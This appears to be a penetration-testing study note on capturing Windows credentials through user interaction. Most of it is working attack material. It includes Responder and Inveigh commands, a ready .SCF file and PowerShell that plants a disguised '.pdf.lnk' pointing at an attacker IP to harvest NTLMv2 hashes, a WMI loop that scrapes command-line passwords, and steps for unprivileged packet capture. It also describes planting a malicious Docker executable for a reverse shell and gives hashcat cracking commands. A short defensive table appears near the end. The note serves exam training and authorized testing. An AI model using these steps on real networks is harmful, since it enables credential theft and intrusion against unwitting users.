# 👥 01_Users_interaction
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WINPE_HUB]]

> [!TLDR]
> **WHEN:** Direct technical privilege escalation is blocked, but you have write access to a shared folder or can monitor local processes.
>
> **FLOW:** IDENTIFY TARGET SHARE → PLANT MALICIOUS FILE (.LNK/.SCF) → START RESPONDER → WAIT FOR AUTH → CRACK HASH
>
> **PRIMARY CHECKS:** `Responder`, `Inveigh`, WMI Process Monitoring, Npcap permissions
>
> **GOAL:** Harvest cleartext credentials or NTLMv2 hashes via SMB authentication triggers for offline cracking or relay attacks.

---

## 🎯 OBJECTIVE

Exploit the human element and Windows trust relationships. By placing specially crafted files in heavily accessed network shares, you can trick users or automated services into authenticating to your attacker machine, revealing their credentials.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Start Responder to listen for NTLM/SMB requests
sudo responder -wrf -v -I tun0

# Alternative: Windows-native Inveigh (if running on a compromised host)
Invoke-Inveigh -ConsoleOutput Y -LLMNR Y -NBT Y -mDNS Y
```

## Manual

### Environment Checks

```cmd
# Check for unprivileged packet capture (Wireshark/Npcap misconfig)
dir "C:\Program Files\Wireshark"
# If "Restrict driver's access to Administrators" is unchecked, standard users can capture traffic.

# Monitor process command lines for cleartext creds (PowerShell)
while($true) {
  $p1 = Get-WmiObject Win32_Process | Select-Object CommandLine
  Start-Sleep 2
  $p2 = Get-WmiObject Win32_Process | Select-Object CommandLine
  Compare-Object -ReferenceObject $p1 -DifferenceObject $p2
}
```

> [!CHECK]  
> **Look for:**
> - Heavily accessed network shares (e.g., `\\fileserver\public`).
> - Scheduled tasks running as service accounts (SCM, SQL, Backup).
> - Npcap installed without admin restriction.

---

# 🧭 02 — DECISION TREE

```text
                     NEED CREDS / ESCALATION
                          │
                          ▼
                 Can I write to a network share?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Plant .LNK/.SCF  Can I monitor local processes?
              (Hash Capture)        │
                    │             YES
                    ▼               │
              Start Responder       ▼
                    │         Run WMI CommandLine Monitor
                    ▼               │
              Wait for Auth         ▼
                    │         Catch `net use` / script creds
                    ▼               │
              Crack Hash (5600)    NO
                    │               │
                   YES              ▼
                    │         Check for unprivileged Npcap
                    ▼               │
              Use New Creds         ▼
                              Run tcpdump / net-creds
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Malicious .LNK / .SCF Files (Hash Capture)

> [!WHEN]  
> You have write access to a shared folder accessed by target users or services.

### CHECK
Identify a high-traffic share (e.g., `\\server\IT_Docs`).

### EXPLOIT (.SCF - Legacy/Older Windows)
Create `@Update.scf` (the `@` ensures it sorts to the top):
```ini
[Shell]
Command=2
IconFile=\\172.16.5.200\share\legit.ico
[Taskbar]
Command=ToggleDesktop
```

### EXPLOIT (.LNK - Modern Windows, Server 2019+)
Create via PowerShell:
```powershell
$objShell = New-Object -ComObject WScript.Shell
$lnk = $objShell.CreateShortcut("\\<SHARE_PATH>\@Quarterly_Report.pdf.lnk")
$lnk.TargetPath = "\\172.16.5.200\fake\share"
$lnk.IconLocation = "%windir%\system32\shell32.dll, 3"
$lnk.WindowStyle = 1
$lnk.Save()
```

### VERIFY
Check Responder console for incoming NTLMv2 hashes:
```text
[SMB] NTLMv2-SSP Client   : 10.129.43.30
[SMB] NTLMv2-SSP Username : DOMAIN\Administrator  
[SMB] NTLMv2-SSP Hash     : Administrator::DOMAIN:hash...
```

---

## Attack Vector 2 — Process Command Line Monitoring

> [!WHEN]  
> You have a shell on a machine and suspect admins/scripts are passing credentials in plaintext via CLI.

### EXPLOIT
Run the WMI monitoring loop (see Discovery). Look for:
- `net use \\server\share /user:DOMAIN\svc_account Password123`
- `powershell.exe -Command "Connect-SqlServer -Password '...'"`

### NEXT
Immediately use the captured credentials for lateral movement before the session ends.

---

## Attack Vector 3 — Unprivileged Traffic Capture

> [!WHEN]  
> Wireshark/Npcap is installed, and the "Restrict driver's access to Administrators" box was left unchecked during install.

### EXPLOIT
```cmd
# Standard user can run Wireshark or dumpcap
"C:\Program Files\Wireshark\dumpcap.exe" -i 2 -w C:\temp\capture.pcap

# Or use net-creds on Linux if you can route traffic
net-creds -i tun0
```

### VERIFY
Open `capture.pcap` in Wireshark and filter for `ftp`, `telnet`, `http`, or `smb` to find cleartext credentials.

---

## Attack Vector 4 — Vulnerable Service Exploitation (Docker Desktop)

> [!WHEN]  
> Docker Desktop < 2.1.0.1 is installed.

### CHECK
```cmd
docker --version
icacls C:\PROGRAMDATA\DockerDesktop\version-bin\
```

### EXPLOIT
If `BUILTIN\Users` has write access:
1. Place a malicious `docker-credential-wincred.exe` in `C:\PROGRAMDATA\DockerDesktop\version-bin\`.
2. Wait for an admin to run `docker login` or restart Docker.
3. The executable runs with elevated privileges, yielding a reverse shell or credential dump.

---

# 🧪 04 — VERIFICATION

After capturing a hash:

```bash
# Crack NetNTLMv2 with Hashcat
hashcat -m 5600 captured_hash.txt /usr/share/wordlists/rockyou.txt

# Verify cracked password
echo "Cracked: Welcome1"
```

> [!SUCCESS]  
> Hash is cracked, or cleartext credentials are confirmed valid via `netexec` or `evil-winrm`.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Leaving malicious files in shared drives is a major detection risk and can trigger alerts for other users.

### Action
```cmd
# Delete planted files from the share
del "\\server\share\@Update.scf"
del "\\server\share\@Quarterly_Report.pdf.lnk"

# Stop Responder on attack machine
# (Ctrl+C)
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
USER INTERACTION ATTACKS
│
├── Identify High-Traffic Share
├── Craft .LNK or .SCF file pointing to attacker IP
├── Start Responder (-wrf)
├── Wait for User/Service to browse folder
├── Capture NTLMv2 Hash
└── Crack (Hashcat -m 5600) or Relay
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Start Responder|`sudo responder -wrf -v -I tun0`|
|Create .LNK (PS)|`$lnk = (New-Object -Com WScript.Shell).CreateShortcut("file.lnk")`|
|WMI Proc Monitor|`Get-WmiObject Win32_Process \| Select CommandLine`|
|Crack NTLMv2|`hashcat -m 5600 hash.txt rockyou.txt`|
|Check Npcap|`dir "C:\Program Files\Wireshark"`|
|Inveigh (Win)|`Invoke-Inveigh -ConsoleOutput Y`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Hash Capture (.LNK/.SCF)|SMB auth to external/unknown IPs|Block outbound SMB; Disable LLMNR/NBT-NS|
|Process Monitoring|WMI event subscriptions / high WMI usage|Restrict WMI permissions; Audit CLI args|
|Npcap Abuse|Non-admin running `dumpcap.exe`|Enforce "Restrict to Administrators" during install|
|Docker CVE|Unexpected exe in `version-bin`|Update Docker Desktop; Restrict folder ACLs|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **When technical exploits fail, target the workflow.** Users browsing shared folders and admins running scripts with plaintext passwords are highly reliable, low-noise paths to domain compromise.

> [!TLDR]  
> **1. Find Share → 2. Plant .LNK/.SCF → 3. Run Responder → 4. Capture Hash → 5. Crack/Relay → 6. Clean Up.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WINPE_HUB]]  ·  Manual home → [[README]]

